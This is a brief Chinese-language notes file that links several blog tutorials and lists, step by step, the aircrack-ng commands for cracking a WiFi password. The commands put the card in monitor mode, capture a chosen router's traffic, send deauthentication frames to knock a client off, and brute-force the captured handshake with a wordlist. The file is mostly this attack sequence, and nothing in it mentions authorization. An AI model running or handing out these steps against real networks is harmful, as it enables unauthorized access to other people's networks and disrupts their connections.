# aircrack-ng win教程
https://blog.csdn.net/jehuyang/article/details/105194157

# Aircrack-ng破解无线WIFI密码
https://blog.csdn.net/qq_36119192/article/details/84254622?utm_medium=distribute.pc_relevant.none-task-blog-title-4&spm=1001.2101.3001.4242

破解无线wifi可以分为以下几步：

查看网卡名字：iwconfig

设置网卡为监听模式：airmon-ng  start wlan0

扫描附近的WIFI：airodump-ng  wlan0mon

选定一个路由器，并监听其流量：airodump-ng -w tplink -c 11 --bssid BC:46:99:3D:66:D6 wlan0mon

选定连接的一个客户端，进行攻击：aireplay-ng -0 50 -a BC:46:99:3D:66:D6 -c A0:AF:BD:D8:E6:31  wlan0mon

对抓取到的cap包进行暴力破解：aircrack-ng  -w  password.txt  -b BC:46:99:3D:66:D6 tplink-01.cap 

查看无线网卡名字：iwconfig   或者  ifconfig  -a   都可以


#  使用Aircrack-ng进行wifi渗透

https://www.jianshu.com/p/fd16236057df